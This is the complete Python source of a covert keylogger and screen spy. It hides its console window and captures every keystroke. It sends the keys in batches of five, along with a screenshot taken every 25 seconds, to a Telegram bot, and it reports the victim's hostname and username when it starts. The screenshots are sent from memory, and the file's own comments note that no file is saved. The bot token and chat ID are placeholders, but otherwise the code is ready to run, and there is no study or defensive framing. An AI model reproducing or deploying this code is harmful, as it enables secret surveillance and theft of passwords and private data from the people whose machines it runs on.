import os
import time
import threading
from datetime import datetime
import requests
from io import BytesIO
import socket
import sys

try:
    import keyboard
    KEYBOARD_AVAILABLE = True
except:
    KEYBOARD_AVAILABLE = False

try:
    import pyautogui
    PYAUTOGUI_AVAILABLE = True
except:
    PYAUTOGUI_AVAILABLE = False

try:
    from PIL import Image
    PIL_AVAILABLE = True
except:
    PIL_AVAILABLE = False

try:
    import win32gui
    import win32con
    win32gui.ShowWindow(win32gui.GetForegroundWindow(), win32con.SW_HIDE)
except:
    pass

TOKEN = "telegram API_token"
CHAT_ID = "telegram ID"

HOSTNAME = socket.gethostname()
USERNAME = os.getlogin()

def send_message(text, retry=3):
    """Send text message to Telegram"""
    for i in range(retry):
        try:
            url = f"https://api.telegram.org/bot{TOKEN}/sendMessage"
            r = requests.post(url, json={"chat_id": CHAT_ID, "text": text}, timeout=10)
            if r.status_code == 200:
                return True
        except:
            pass
        time.sleep(2)
    return False

def send_photo_from_memory(image, caption="", retry=5):
    """Send screenshot directly from RAM - NO FILE SAVED"""
    for i in range(retry):
        try:
            url = f"https://api.telegram.org/bot{TOKEN}/sendPhoto"
            buffer = BytesIO()
            image.save(buffer, format='JPEG', quality=85, optimize=True)
            buffer.seek(0)
            files = {'photo': ('screenshot.jpg', buffer, 'image/jpeg')}
            data = {'chat_id': CHAT_ID, 'caption': caption}
            r = requests.post(url, files=files, data=data, timeout=30)
            if r.status_code == 200:
                return True
        except:
            pass
        time.sleep(2)
    return False

startup_msg = (
    f"✅ SYSTEM STARTED\n"
    f"💻 Device: {HOSTNAME}\n"
    f"👤 User: {USERNAME}\n"
    f"🕒 {datetime.now().strftime('%Y-%m-%d %H:%M:%S')}\n"
    f"📱 Telegram: @ochobot911"
)
send_message(startup_msg)

print("=" * 55)
print(f"💻 DEVICE: {HOSTNAME}")
print(f"👤 USER: {USERNAME}")
print("=" * 55)
print("[+] SYSTEM RUNNING!")
print("[+] Screenshot every 25 seconds")
print("[+] Keylog every 5 keys")
print("[+] Press Ctrl+C to stop")
print("=" * 55)

class Keylogger:
    def __init__(self):
        self.running = True
        self.total_screenshot = 0
        self.buffer = []

    def log_key(self, key):
        try:
            if key == 'space':
                key = ' '
            elif key == 'enter':
                key = '\n'
            elif key == 'backspace':
                key = '[BS]'
            elif key == 'tab':
                key = '[TAB]'
            elif len(key) > 1:
                key = f'[{key.upper()}]'

            self.buffer.append(key)

            if len(self.buffer) >= 5:
                msg = (
                    f"📝 KEYLOG\n"
                    f"💻 {HOSTNAME}\n"
                    f"{'-' * 15}\n"
                    f"{''.join(self.buffer)}"
                )
                send_message(msg)
                self.buffer = []
        except:
            pass

    def take_screenshot(self):
        """Take screenshot and send directly to Telegram - NO FILE SAVED"""
        if not PYAUTOGUI_AVAILABLE:
            return

        try:
            print(f"[*] Taking screenshot #{self.total_screenshot + 1}...")

            screenshot = pyautogui.screenshot()
            self.total_screenshot += 1
            
            caption = (
                f"📸 SCREENSHOT #{self.total_screenshot}\n"
                f"💻 Device: {HOSTNAME}\n"
                f"👤 User: {USERNAME}\n"
                f"🕒 {datetime.now().strftime('%Y-%m-%d %H:%M:%S')}"
            )

            success = send_photo_from_memory(screenshot, caption)

            if success:
                print(f"[+] Screenshot #{self.total_screenshot} SENT!")
            else:
                print(f"[-] Screenshot #{self.total_screenshot} FAILED!")
                send_message(f"❌ SCREENSHOT #{self.total_screenshot} FAILED\n💻 {HOSTNAME}")

        except Exception as e:
            print(f"[ERROR] Screenshot: {e}")

    def keyboard_thread(self):
        while self.running:
            try:
                e = keyboard.read_event(suppress=True)
                if e.event_type == keyboard.KEY_DOWN:
                    self.log_key(e.name)
            except:
                time.sleep(1)

    def screenshot_thread(self):
        """Take screenshot every 25 seconds"""
        # Wait 5 seconds before first screenshot
        time.sleep(5)

        while self.running:
            try:
                self.take_screenshot()

                # Wait EXACT 25 seconds
                for _ in range(25):
                    if not self.running:
                        break
                    time.sleep(1)

            except Exception as e:
                print(f"[ERROR] Screenshot thread: {e}")
                time.sleep(25)

    def start(self):
        threads = []

        if KEYBOARD_AVAILABLE:
            t1 = threading.Thread(target=self.keyboard_thread, daemon=True)
            t1.start()
            threads.append(t1)
            print("[+] Keyboard monitoring ON")
        else:
            print("[!] Keyboard monitoring OFF")

        if PYAUTOGUI_AVAILABLE:
            t2 = threading.Thread(target=self.screenshot_thread, daemon=True)
            t2.start()
            threads.append(t2)
            print("[+] Screenshot monitoring ON (25 seconds)")
        else:
            print("[!] Screenshot monitoring OFF")

        print("=" * 55)
        print("[+] Waiting for first screenshot... (5 seconds)")
        print("=" * 55)

        try:
            while self.running:
                time.sleep(1)
        except KeyboardInterrupt:
            print("\n[+] Stopping...")
        finally:
            self.running = False
            if self.buffer:
                msg = (
                    f"📝 KEYLOG (REMAINING)\n"
                    f"💻 {HOSTNAME}\n"
                    f"{'-' * 15}\n"
                    f"{''.join(self.buffer)}"
                )
                send_message(msg)
            send_message(
                f"🛑 SYSTEM STOPPED\n"
                f"💻 {HOSTNAME}\n"
                f"📸 Total screenshots: {self.total_screenshot}"
            )
            for t in threads:
                t.join(timeout=1)

if __name__ == "__main__":
    if not KEYBOARD_AVAILABLE and not PYAUTOGUI_AVAILABLE:
        print("[-] No monitoring capabilities available!")
        exit(1)

    app = Keylogger()
    app.start()
